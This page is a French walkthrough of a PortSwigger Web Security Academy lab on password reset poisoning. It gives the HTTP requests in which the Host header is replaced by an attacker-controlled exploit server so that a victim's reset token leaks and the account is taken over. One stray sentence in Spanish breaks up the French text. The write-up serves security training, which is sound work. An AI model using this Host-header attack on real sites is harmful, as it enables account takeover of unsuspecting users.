---
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Empoisonnement basique du mécanisme de réinitialisation de mot de passe

### Basic password reset poisoning

{% embed url="https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning" %}

**Description du laboratoire**

Ce laboratoire présente une vulnérabilité d’empoisonnement du processus de réinitialisation de mot de passe.\
L’utilisateur **carlos** clique sans précaution sur tous les liens reçus par email.

Objectif :

* Exploiter cette faille afin de récupérer un lien de réinitialisation valide
* Se connecter au compte de **carlos**

Identifiants fournis :

* Utilisateur : **wiener**
* Mot de passe : **peter**

Tous les emails envoyés à ce compte sont consultables via le client mail de l’**exploit server**.

**Observation initiale**

L’application propose une fonctionnalité **“Forgot password”** permettant de demander une réinitialisation de mot de passe à partir d’un nom d’utilisateur.

<figure><img src="../../.gitbook/assets/{79F16CC4-9A45-43A9-9309-6725EE8FB3AA}.png" alt=""><figcaption></figcaption></figure>

Lorsque l’on saisit l’utilisateur `wiener`, un email de réinitialisation est correctement envoyé.

<figure><img src="../../.gitbook/assets/{318DA2A8-155E-4418-BF24-EC95DC4F03CA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{FE0FC431-30DB-4841-87BE-A60CA7741F98}.png" alt=""><figcaption></figcaption></figure>

**Analyse de la requête backend**

La requête HTTP envoyée lors de la demande de réinitialisation est la suivante :

```http
POST /forgot-password HTTP/2
Host: 0af900f303cc106580bb030b00540086.web-security-academy.net
Cookie: session=Ao8thWvlDIgT46OxVL6hKR8lEBRU9H0i; _lab=46%7cMCwCFBQ4z%2fbgtHq4LZdE21KsQdP7n%2btxAhQUsbbmCpEAs2e6hfs40NpqVQzze60ZABOtmiZENKrkIeRhtjQpq7wGfTR4ACkfX%2fy3xiyS2hre0cnWFJ4KZTfb8HXE5b8FT19JGn3t24n5uFzD7iCcyveBexzEgHZ3I%2fpT%2bPde%2bB%2bkXac%3d
Content-Length: 53

csrf=Tk00wDOWaQI4cw34e6fwZ4dXAlXQhXD7&username=wiener
```

<figure><img src="../../.gitbook/assets/{610E551A-ADF4-44AA-9CAB-1E14A7BE1ADA}.png" alt=""><figcaption></figcaption></figure>

**Test de manipulation du Host**

En remplaçant la valeur du header `Host` par un domaine arbitraire (par exemple `test.com`), le serveur traite toujours la requête comme valide et génère le lien de réinitialisation à partir de ce Host modifié.

```http
Host: test.com
```

vemos que la pagina me lo interpreta igual el contenido de la pagina del host normal

<figure><img src="../../.gitbook/assets/{18B042AA-CDE1-4AB4-809F-9DCAC6FF7DEF}.png" alt=""><figcaption></figcaption></figure>

Cela confirme une **confiance excessive dans l’en-tête Host**.

**Exploitation de la vulnérabilité**

L’attaque consiste à :

1. Modifier le header `Host` pour y placer le domaine de l’**exploit server**
2. Demander une réinitialisation pour l’utilisateur **carlos**

Requête exploitée :

```http
POST /forgot-password HTTP/2
Host: exploit-0a5c001303a8105f80b302b10120000a.exploit-server.net
Cookie: session=Ao8thWvlDIgT46OxVL6hKR8lEBRU9H0i; _lab=46%7cMCwCFBQ4z%2fbgtHq4LZdE21KsQdP7n%2btxAhQUsbbmCpEAs2e6hfs40NpqVQzze60ZABOtmiZENKrkIeRhtjQpq7wGfTR4ACkfX%2fy3xiyS2hre0cnWFJ4KZTfb8HXE5b8FT19JGn3t24n5uFzD7iCcyveBexzEgHZ3I%2fpT%2bPde%2bB%2bkXac%3d
Content-Length: 53

csrf=Tk00wDOWaQI4cw34e6fwZ4dXAlXQhXD7&username=carlos
```

**Résultat**

* Le serveur génère un lien de réinitialisation basé sur le **Host contrôlé par l’attaquant**
* L’utilisateur **carlos** clique sur ce lien piégé reçu par email
* Le token de réinitialisation est alors visible dans les logs de l’exploit server
* Il est possible de définir un nouveau mot de passe pour le compte **carlos**
* Connexion réussie au compte ciblé

<figure><img src="../../.gitbook/assets/{03810734-51A0-4EDA-8290-234DD37A1E85}.png" alt=""><figcaption></figcaption></figure>
